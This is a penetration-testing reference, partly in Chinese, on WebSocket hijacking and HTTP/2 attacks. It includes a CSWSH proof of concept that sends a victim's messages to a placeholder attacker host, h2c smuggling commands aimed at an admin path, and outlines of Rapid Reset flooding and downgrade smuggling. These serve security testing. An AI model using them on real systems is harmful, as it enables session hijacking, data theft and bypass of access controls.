---
title: "WebSocket & HTTP/2 Protocol Security"
domain: protocol
tags: [websocket, cswsh, http2, h2c, hpack, smuggling, origin, socket-io, 协议攻击, 长连接]
summary: "Test WebSocket CSWSH, origin bypasses, message injection, and HTTP/2 h2c smuggling, pseudo-header injection, and downgrade flaws."
---

# WebSocket & HTTP/2 Protocol Security

## 0. QUICK START

During proxy or raw traffic review, watch for:

```http
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Sec-WebSocket-Protocol: optional-subprotocol
```

Server success response indicators:

```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

**Routing note**: in Burp/browser DevTools, filter for `101` and `Upgrade: websocket`; for deeper API testing, align authn/authz models through `api-sec`.

---

## 1. PROTOCOL BASICS

### Client request (typical)

- **`Upgrade: websocket`** and **`Connection: Upgrade`** — required upgrade handshake.
- **`Sec-WebSocket-Key`** — base64 nonce; server hashes with magic GUID and responds with **`Sec-WebSocket-Accept`**.
- **`Sec-WebSocket-Version: 13`** — current standard version for browser interoperability.

### Server response

- **`HTTP/1.1 101 Switching Protocols`** — handshake complete; subsequent frames are WebSocket binary/text frames per RFC.

Minimal conceptual flow:

```text
Client: HTTP GET + Upgrade headers
Server: 101 + Sec-WebSocket-Accept
Channel: framed messages (text/binary), ping/pong, close
```

---

## 2. CROSS-SITE WEBSOCKET HIJACKING (CSWSH)

### Condition

- The server **does not validate `Origin`** (or equivalent binding) on the WebSocket handshake, **and**
- The victim has an **active session** (cookie-based or browser-stored creds) to the target site.

Then a malicious page loaded in the victim’s browser may open a WebSocket **as the victim**, similar in spirit to CSRF but for a **persistent bidirectional channel**.

### Proof-of-concept pattern (local lab target)

```javascript
const ws = new WebSocket('wss://vulnerable.example.com/messages');
ws.onopen = () => { ws.send('HELLO'); };
ws.onmessage = (event) => {
  fetch('https://attacker.example.net/?' + encodeURIComponent(event.data));
};
```

**Testing notes**: Confirm whether **`Origin`** is checked, whether **cookies** are sent (`SameSite` rules), and whether **subprotocol** or **custom headers** are required—missing checks increase CSWSH risk.

---

## 3. TESTING WITH TOOLS

### wsrepl

```bash
pip install wsrepl
wsrepl -u wss://target.example.com/ws -P auth_plugin.py
```

Use a **plugin** to reproduce browser cookies, headers, or token refresh during the WebSocket lifecycle.

### ws-harness (bridge to HTTP for other tools)

```bash
python ws-harness.py -u "ws://127.0.0.1:8765/path" -m ./message.txt
```

Example downstream use with SQL injection tooling over the bridged HTTP surface (adjust URL to local listener):

```bash
sqlmap -u "http://127.0.0.1:8000/?fuzz=test" --batch
```

### Burp Suite ecosystem

- **SocketSleuth** — inspect and manipulate WebSocket traffic inside Burp.
- **WebSocket Turbo Intruder** — high-rate or scripted message fuzzing.

---

## 4. COMMON VULNERABILITIES

| Issue | Why it matters |
|-------|----------------|
| Missing **`Origin`** validation | Enables **CSWSH** from attacker-controlled pages |
| **Auth token in URL** (`wss://host/ws?token=...`) | Logs, proxies, Referer leakage, browser history |
| **No rate limiting** on messages | Abuse, brute force, DoS |
| **`ws://` instead of `wss://`** | Cleartext on the wire (MITM) |
| **Injection in message bodies** | SQLi, command injection, or XSS if content is stored/reflected elsewhere |

Example sensitive URL anti-pattern:

```text
wss://api.example.com/stream?access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

Prefer **Sec-WebSocket-Protocol**, **first-message auth**, or **cookie + CSRF token** patterns aligned with product constraints.

---

## 5. DECISION TREE

1. **Identify endpoint** — From JS bundles, Swagger, or `101` responses; note `wss` vs `ws`.
2. **Handshake review** — Are **`Origin`**, **Host**, and **Cookie** policies correct? Any token in query string?
3. **Session binding** — Reconnect with **another user’s** cookie jar in Burp; compare subscription topics and data leakage.
4. **CSWSH** — Load a **local HTML** page that connects to the target with victim session active; verify server rejects wrong **Origin** or uses non-cookie secret.
5. **Message semantics** — Fuzz JSON/text payloads for injection; mirror same logic as HTTP API testing.
6. **Transport** — Flag **`ws://`** in production; verify TLS and HSTS alignment.

---

## HTTP/2 Protocol Attack Surface

## 攻击面总览

| 特性 | 攻击面 |
|------|--------|
| 二进制分帧 | 帧级操纵、解析器差异 |
| HPACK 压缩 | 压缩 oracle(CRIME/BREACH)、表投毒 |
| 多路复用 | 单包竞态、RST_STREAM 泛洪 |
| Server push | 未经请求的推送缓存投毒 |
| 伪头(`:method`/`:path`/`:authority`/`:scheme`) | 注入、请求分裂、路径差异 |

## h2c 明文走私

h2c 是经 HTTP/1.1 `Upgrade` 协商的无 TLS HTTP/2。反向代理若盲目转发 `Upgrade: h2c` 头，可绕过代理层访问控制(路径 ACL、WAF、限流、鉴权、IP 限制)。

```bash
curl -v --http1.1 https://target.com/ \
  -H "Upgrade: h2c" \
  -H "HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA" \
  -H "Connection: Upgrade, HTTP2-Settings"
# 101 Switching Protocols → h2c 支持
```

```bash
# h2csmuggler
python3 h2csmuggler.py -x https://target.com/ --test
python3 h2csmuggler.py -x https://target.com/ -X GET -p /admin/users
```

## 伪头注入

- 路径差异: `:path: /public/../admin/users` → 代理匹配 `/public/*`，后端归一化到 `/admin`。
- 重复伪头: 代理用第一个 `:path` 路由，后端用最后一个。
- authority vs Host 不一致: `:authority: public.target.com` + `host: admin.internal.target.com`。
- scheme 操纵: `:scheme: http` 可能被后端当"内部"请求。

## HPACK 压缩攻击

- CRIME/BREACH: 攻击者控制部分头 + 同上下文秘密 → 匹配猜测→更小帧→oracle(比原 CRIME 难，HPACK 用静态+动态表)。
- 动态表投毒: 连接复用场景下跨请求泄漏。

## 多路复用滥用

- 单包攻击(竞态): 多个请求打包进同一 TCP 段，服务端真正同时处理。用 `h2` 库一次 `sendall` 发全部帧。
- RST_STREAM 泛洪(CVE-2023-44487 "Rapid Reset"): HEADERS→RST_STREAM 循环，客户端不等待响应，放大服务端 CPU。
- PRIORITY 操纵: exclusive+weight=256 饿死其他请求。

## H2→H1 降级缺陷

- 二进制头注入: H2 头值内 `\r\n` 是合法数据，降级 H1 时变成真实换行→头注入。
- Transfer-Encoding 走私: H2 规范禁止 `transfer-encoding`，代理降级时透传→后端 chunked→H2.TE。
- Content-Length 不一致: H2 用帧长，代理降级生成 CL 与攻击者 CL 冲突→走私。
- 头名大小写: H2 要求小写，`Transfer-Encoding` 大写非法但可能透传为合法 H1 头。

## 工具

| 工具 | 用途 |
|------|------|
| h2csmuggler | h2c 升级走私 |
| http2smugl | H2 特定 desync |
| h2 (Python) | H2 协议库造帧 |
| nghttp2 | H2 客户端/服务端 |
| Burp HTTP Request Smuggler | 自动化变体扫描 |
| curl --http2 | 快速探测 |
